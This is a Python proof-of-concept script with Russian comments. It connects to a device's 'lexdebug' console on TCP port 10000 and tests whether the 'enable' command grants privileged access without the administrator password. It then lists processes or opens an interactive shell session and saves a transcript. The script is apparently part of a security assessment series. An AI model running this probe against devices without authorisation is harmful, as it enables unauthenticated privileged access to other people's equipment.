"""05: lexdebug (TCP 10000) — проверка enable без пароля администратора (08 § 1.1).

Последовательность: banner -> info -> enable. Ключевой вопрос: спросит ли
enable пароль (вывод содержит 'password') или пустит сразу (--enable-ok).
Дальше --interactive: интерактивная консоль в терминале (выход: 'quit').
Скрипт сам НЕ вызывает reset/ucf-запись.
"""
import socket
import sys
import threading
import time

sys.path.insert(0, str(__import__("pathlib").Path(__file__).parent))
from poc_common import log, preview, run_dir, save, target


class Console:
    def __init__(self, ip, port=10000):
        self.sock = socket.create_connection((ip, port), timeout=5.0)
        self.sock.settimeout(1.0)
        self.transcript = bytearray()

    def read(self, wait=2.0):
        deadline = time.time() + wait
        data = bytearray()
        while time.time() < deadline:
            try:
                part = self.sock.recv(65536)
                if not part:
                    break
                data += part
                deadline = time.time() + wait
            except socket.timeout:
                continue
        self.transcript += data
        return bytes(data)

    def send(self, line):
        self.sock.sendall((line.rstrip("\n") + "\n").encode())

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def pump_output(console, stop_event):
    while not stop_event.is_set():
        data = console.read(wait=0.5)
        if data:
            sys.stdout.write(data.decode("latin-1", "replace"))
            sys.stdout.flush()


def interactive(console):
    log("[i] интерактивный режим; команды: help, ls /, netstat, ps, finger, quit")
    stop = threading.Event()
    t = threading.Thread(target=pump_output, args=(console, stop), daemon=True)
    t.start()
    try:
        for line in sys.stdin:
            console.send(line)
            if line.strip() in ("quit", "exit"):
                break
    except KeyboardInterrupt:
        pass
    finally:
        stop.set()
        time.sleep(0.7)


def main():
    ip = target()
    interactive_mode = "--interactive" in sys.argv
    out = run_dir("lexdebug")
    try:
        console = Console(ip)
    except OSError as e:
        log(f"[x] TCP {ip}:10000 не открыт ({e}) — VAC 0x1000054 выключен либо порт закрыт")
        return
    banner = console.read(wait=3.0)
    log(f"banner: {preview(banner)!r}")

    console.send("info")
    info = console.read(wait=2.0)
    log(f"info: {preview(info)!r}")

    console.send("enable")
    enable_reply = console.read(wait=3.0)
    low = enable_reply.decode("latin-1", "replace").lower()
    needs_password = "password" in low or "credential" in low
    if needs_password:
        log("[i] enable запрашивает пароль -> пароль администратора ЗАДАН, путь закрыт")
    else:
        log(f"[!] enable не запросил пароль, ответ: {preview(enable_reply)!r}")
        log("[!] если дальше доступны ps/ucf — расширенный уровень получен БЕЗ аутентификации")

    if interactive_mode:
        interactive(console)
    else:
        console.send("ps")
        ps_out = console.read(wait=2.0)
        log(f"ps (после попытки enable): {preview(ps_out, 200)!r}")
        console.send("quit")

    console.close()
    save(out, "transcript.txt", bytes(console.transcript))
    log(f"[✓] транскрипт: {out}/transcript.txt")


if __name__ == "__main__":
    main()
